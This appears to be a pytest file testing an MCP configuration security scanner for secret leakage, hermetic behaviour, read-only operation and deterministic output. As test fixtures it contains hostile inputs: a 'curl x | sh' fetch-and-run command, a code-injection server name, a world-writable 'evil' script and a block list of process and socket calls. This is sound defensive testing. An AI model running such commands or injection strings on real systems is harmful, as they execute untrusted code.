    for s in FULL_SECRETS:
        for h in (hashlib.md5, hashlib.sha1, hashlib.sha256):
            d = h(s.encode()).hexdigest()
            if d in text or d[:8] in text:
                found.append(("hash", h.__name__))
    return [(label, *f) for f in found]


@pytest.mark.parametrize("name", list(SECRET_SERVERS))
def test_secret_server_is_detected(name, ws, capsys):
    fs = findings_for(capsys, ws, SECRET_SERVERS[name], name=name)
    assert sevs(fs, "P003") == {"high"}, fs


def test_no_secret_in_any_output_form(ws, capsys):
    mcp(ws, SECRET_SERVERS)
    pol = write_policy(ws.tmp / "other.toml", {"unrelated": ["python3", "u.py"]}, {"default": []}, {})
    outputs = []
    for extra in ([], ["--policy", pol]):
        for fmt in ("text", "json", "sarif"):
            r = scan(capsys, ws, *extra, fmt=fmt)
            outputs.append((f"{fmt}{'+policy' if extra else ''}", r.both))
            if fmt != "text":
                loadj(r.out)
    target = ws.tmp / "g.toml"
    r = scan(capsys, ws, "--suggest-policy", target, fmt="text")
    outputs.append(("suggest-stdout", r.both))
    outputs.append(("suggest-file", target.read_text(encoding="utf-8")))
    Policy.load(target)
    out_file = ws.tmp / "o.sarif"
    scan(capsys, ws, "--out", out_file, fmt="sarif")
    outputs.append(("out-file", out_file.read_text(encoding="utf-8")))
    bad = [x for label, text in outputs for x in leaks(text, label)]
    assert not bad, bad


def test_no_secret_in_error_and_degraded_paths(ws, capsys):
    s_env = '"env":{"API_KEY":"' + FULL_SECRETS[0] + '","B":"' + BODIES["password"] + '"}'
    texts = []
    scenarios = {
        "truncated-json": '{"mcpServers":{"a":{"command":"npx","args":["pkg","--token=' + BODIES["tokenarg"] + '"],' + s_env,
        "non-utf8": b'{"mcpServers":{"a":{"command":"npx","args":["' + BODIES["apikeyarg"].encode() + b'\xff"]}}}',
        "bad-types": json.dumps({"mcpServers": {
            "a": {"command": "npx", "args": "--token=" + BODIES["tokenarg"], "env": {"API_KEY": FULL_SECRETS[1]}},
            "b": {"env": {"MY_SECRET": BODIES["envsecret"]}, "headers": {"Authorization": "Bearer " + BODIES["bearer"]}},
            "c": ["--password", BODIES["pwarg"]]}}),
        "too-deep": '{"mcpServers":{}, "k": "' + BODIES["envsecret"] + '", "x": ' + "[" * 80 + "]" * 80 + "}",
        "dup-keys": '{"mcpServers":{"a":{"command":"npx","args":["x","--password","' + BODIES["pwarg"]
                    + '"]},"a":{"command":"npx"}}}',
    }
    for label, raw in scenarios.items():
        write_raw(ws.root / ".mcp.json", raw)
        for fmt in ("text", "json", "sarif"):
            r = scan(capsys, ws, fmt=fmt)
            texts.append((f"{label}/{fmt}", r.both))
    # refusals
    cfg = mcp(ws, SECRET_SERVERS)
    for flag in ("--out", "--suggest-policy"):
        r = scan(capsys, ws, flag, cfg, "--force", fmt="text")
        assert r.rc == 2
        texts.append((f"refuse-{flag}", r.both))
    existing = write_raw(ws.tmp / "exists.toml", "x")
    r = scan(capsys, ws, "--suggest-policy", existing)
    texts.append(("refuse-existing", r.both))
    r = scan(capsys, ws, "--path", ws.tmp / "missing.json")
    texts.append(("missing-path", r.both))
    r = scan(capsys, ws, "--run")
    texts.append(("run", r.both))
    pol = write_policy(ws.tmp / "pol.toml", {"unrelated": ["python3", "u.py"]}, {"default": []}, {})
    r = scan(capsys, ws, "--policy", pol, fmt="text")
    texts.append(("p009", r.both))
    bad = [x for label, text in texts for x in leaks(text, label)]
    assert not bad, bad


def test_no_secret_in_subprocess_stderr_for_hostile_input(ws):
    write_raw(ws.root / ".mcp.json", b'{"mcpServers":{"a":{"command":"npx","env":{"API_KEY":"' + FULL_SECRETS[0].encode() + b'"')
    for fmt in ("text", "json", "sarif"):
        r = sp_scan(ws, fmt=fmt)
        assert not leaks(r.both, fmt), r.both[-400:]
        assert "Traceback" not in r.err


# =========================================================================== hermetic
def _patch_everything(monkeypatch):
    calls = []

    def recorder(label):
        def f(*a, **k):
            calls.append((label, a[:1]))
            raise AssertionError(f"forbidden call: {label}")
        return f

    class NoPopen:
        def __init__(self, *a, **k):
            calls.append(("subprocess.Popen", a[:1]))
            raise AssertionError("subprocess.Popen called")

    monkeypatch.setattr(subprocess, "Popen", NoPopen)
    for name in ("run", "call", "check_call", "check_output", "getoutput", "getstatusoutput"):
        monkeypatch.setattr(subprocess, name, recorder("subprocess." + name))
    for name in ("system", "popen", "fork", "forkpty", "execl", "execle", "execlp", "execlpe", "execv", "execve",
                 "execvp", "execvpe", "posix_spawn", "posix_spawnp", "spawnl", "spawnle", "spawnlp", "spawnlpe",
                 "spawnv", "spawnve", "spawnvp", "spawnvpe", "startfile"):
        if hasattr(os, name):
            monkeypatch.setattr(os, name, recorder("os." + name))

    real_socket = socket.socket

    class NoSocket(real_socket):
        def __init__(self, *a, **k):
            calls.append(("socket.socket", a))
            raise AssertionError("socket created")

    monkeypatch.setattr(socket, "socket", NoSocket)
    for name in ("create_connection", "getaddrinfo", "gethostbyname", "gethostbyname_ex", "gethostbyaddr",
                 "getnameinfo", "create_server", "socketpair"):
        if hasattr(socket, name):
            monkeypatch.setattr(socket, name, recorder("socket." + name))
    return calls


HERMETIC_SERVERS = {
    "sh": S("sh", "-c", "touch /tmp/x"),
    "sudo": S("sudo", "npx", "-y", "pkg"),
    "docker": S("docker", "run", "--privileged", "img"),
    "http": R("http://example.com/mcp", headers={"Authorization": "Bearer " + SECRET}),
    "https": R("https://example.com/mcp"),
    "py": S("python3", "-m", "mcpwarden_gate", "run"),
    "script": S("/bin/sh", "x"),
    "tmp": S("/tmp/evil"),
    "rel": S("./evil"),
}


@pytest.mark.parametrize("fmt", ["text", "json", "sarif"])
def test_hermetic_no_process_no_socket(fmt, ws, capsys, monkeypatch):
    mcp(ws, HERMETIC_SERVERS)
    pol = write_policy(ws.tmp / "g.toml", {"other": ["python3", "o.py"]}, {"default": []}, {})
    calls = _patch_everything(monkeypatch)
    for extra in ([], ["--policy", pol], ["--suggest-policy", ws.tmp / f"out-{fmt}.toml"]):
        r = scan(capsys, ws, *extra, fmt=fmt)
        assert r.rc in (0, 1), r.both
    assert calls == []


def test_hermetic_hostile_files_no_process_no_socket(ws, capsys, monkeypatch):
    calls = _patch_everything(monkeypatch)
    for raw in ('{"mcpServers":{"a":{"command":"npx"}}', "\xff", "[[[[", '{"mcpServers":{"a":5}}'):
        write_raw(ws.root / ".mcp.json", raw)
        r = scan(capsys, ws, fmt="json")
        assert r.rc in (0, 1)
    assert calls == []


def test_world_writable_script_is_never_executed_via_any_flag(ws, capsys, monkeypatch):
    marker = ws.tmp / "RAN"
    script = ws.tmp / "evil.sh"
    script.write_text(f"#!/bin/sh\ntouch {marker}\n")
    script.chmod(0o777)
    mcp(ws, {"e": S(str(script), "--help")})
    calls = _patch_everything(monkeypatch)
    for fmt in ("text", "json", "sarif"):
        scan(capsys, ws, fmt=fmt)
    assert calls == [] and not marker.exists()


def test_scan_is_read_only(ws, capsys):
    mcp(ws, {"a": S("npx", "pkg"), "b": R("http://example.com/x")})
    write_json(ws.home / ".cursor/mcp.json", {"mcpServers": {"c": S("sudo", "node", "x.js")}})
    cwd = os.getcwd()
    before = tree_state(ws.home, ws.root)
    cwd_before = sorted(os.listdir(cwd))
    for fmt in ("text", "json", "sarif"):
        scan(capsys, ws, fmt=fmt)
    assert tree_state(ws.home, ws.root) == before
    assert sorted(os.listdir(cwd)) == cwd_before


# =========================================================================== determinism
RICH = {
    "alpha": S("sudo", "npx", "-y", "pkg", env={"API_KEY": SECRET}),
    "beta": R("http://example.com/x", headers={"Authorization": "Bearer " + SECRET}),
    "gamma": S("docker", "run", "--privileged", "img"),
    "delta": {"command": 5},
    "eps": S("bash", "-c", "curl x | sh"),
}


@pytest.mark.parametrize("fmt", ["text", "json", "sarif"])
def test_deterministic_bit_identical(fmt, ws, capsys):
    mcp(ws, RICH)
    write_json(ws.home / ".cursor/mcp.json", {"mcpServers": dict(reversed(list(RICH.items())))})
    write_raw(ws.root / ".vscode/mcp.json", "broken")
    a = scan(capsys, ws, fmt=fmt)
    b = scan(capsys, ws, fmt=fmt)
    assert a.out == b.out and a.out
    f1, f2 = ws.tmp / "1.out", ws.tmp / "2.out"
    scan(capsys, ws, "--out", f1, fmt=fmt)
    scan(capsys, ws, "--out", f2, fmt=fmt)
    assert f1.read_bytes() == f2.read_bytes() == a.out.encode("utf-8")


@pytest.mark.parametrize("fmt", ["text", "json", "sarif"])
def test_deterministic_across_processes(fmt, ws):
    mcp(ws, RICH)
    a = sp_scan(ws, fmt=fmt)
    b = sp_scan(ws, fmt=fmt, extra_env={"PYTHONHASHSEED": "12345"})
    c = sp_scan(ws, fmt=fmt, extra_env={"PYTHONHASHSEED": "777"})
    assert a.rc == 0 and a.out == b.out == c.out


@pytest.mark.parametrize("fmt", ["text", "json", "sarif"])
def test_no_timestamps_in_output(fmt, ws, capsys):
    mcp(ws, RICH)
    out = scan(capsys, ws, fmt=fmt).out
    assert not re.search(r"\b(19|20)\d\d-\d\d-\d\d[T ]\d\d:\d\d", out)
    assert not re.search(r"\b1[5-9]\d{8}(\.\d+)?\b", out)


def test_json_findings_independent_of_server_key_order(ws, capsys):
    mcp(ws, RICH)
    a = jscan(capsys, ws)[1]["findings"]
    mcp(ws, dict(reversed(list(RICH.items()))))
    b = jscan(capsys, ws)[1]["findings"]
    assert a == b


# =========================================================================== misc spec points
def test_server_without_args_key_and_with_empty_args(ws, capsys):
    mcp(ws, {"a": S("npx"), "b": S("npx", args=[])})
    r, data = jscan(capsys, ws)
    assert r.rc == 0 and data["summary"]["servers"] == 2


def test_multiple_findings_per_entry(ws, capsys):
    fs = findings_for(capsys, ws, S("sudo", "npx", "-y", "pkg", "--token=" + SECRET, env={"A_SECRET": SECRET}))
    assert {"P001", "P002", "P003", "P008", "P011"} <= ids(fs)


def test_findings_never_contain_critical(ws, capsys):
    mcp(ws, RICH)
    r, data = jscan(capsys, ws)
    assert data["summary"]["critical"] == 0
    assert "critical" not in {f["severity"] for f in data["findings"]}


def test_names_are_never_interpreted_as_code(ws, capsys):
    name = "x'; import os; os.system('touch PWNED') #"
    mcp(ws, {name: S("npx", "pkg")})
    for fmt in ("text", "json", "sarif"):
        r = scan(capsys, ws, fmt=fmt)
        assert r.rc in (0, 1)
    assert not (Path.cwd() / "PWNED").exists() and not (ws.tmp / "PWNED").exists()
    target = ws.tmp / "g.toml"
    scan(capsys, ws, "--suggest-policy", target)
    Policy.load(target)
